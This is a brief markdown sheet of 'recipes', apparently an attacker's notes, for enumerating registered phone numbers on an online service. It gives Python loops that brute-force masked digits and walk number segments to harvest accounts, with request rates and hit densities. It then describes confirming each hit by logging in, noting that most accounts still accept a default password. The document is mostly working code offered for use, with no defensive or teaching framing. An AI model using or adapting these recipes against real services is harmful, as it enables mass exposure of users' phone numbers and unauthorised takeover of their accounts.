# Phone enumeration recipes

## Masked phone
`136****7893` = prefix `136`, hidden 4 digits, suffix `7893`.
```python
for mid in range(10000):
    phone = prefix + "%04d" % mid + suffix
    code = check_phone(phone)      # code 0 = registered
```
10k checks ≈ 6 min at 27 rps, ≈ 3 min at 60 rps.

## Segment BFS
A confirmed phone exposes its first 7 digits. Scan `prefix7 + 0000-9999`; every hit joins the queue.
```python
queue = [known_phone[:7]]
seen = set()
while queue:
    seg = queue.pop()
    if seg in seen: continue
    seen.add(seg)
    for last4 in range(10000):
        p = seg + "%04d" % last4
        if registered(p):
            harvest(p)
            queue.append(p[:7])   # same 7-digit cluster
```
Observed density: 2–4 real users per 10k inside a real segment (20–40× the global space).

## Validation
- Confirm each hit with a second login and one data call.
- Expect 10–20% of accounts to reject the default password (changed).
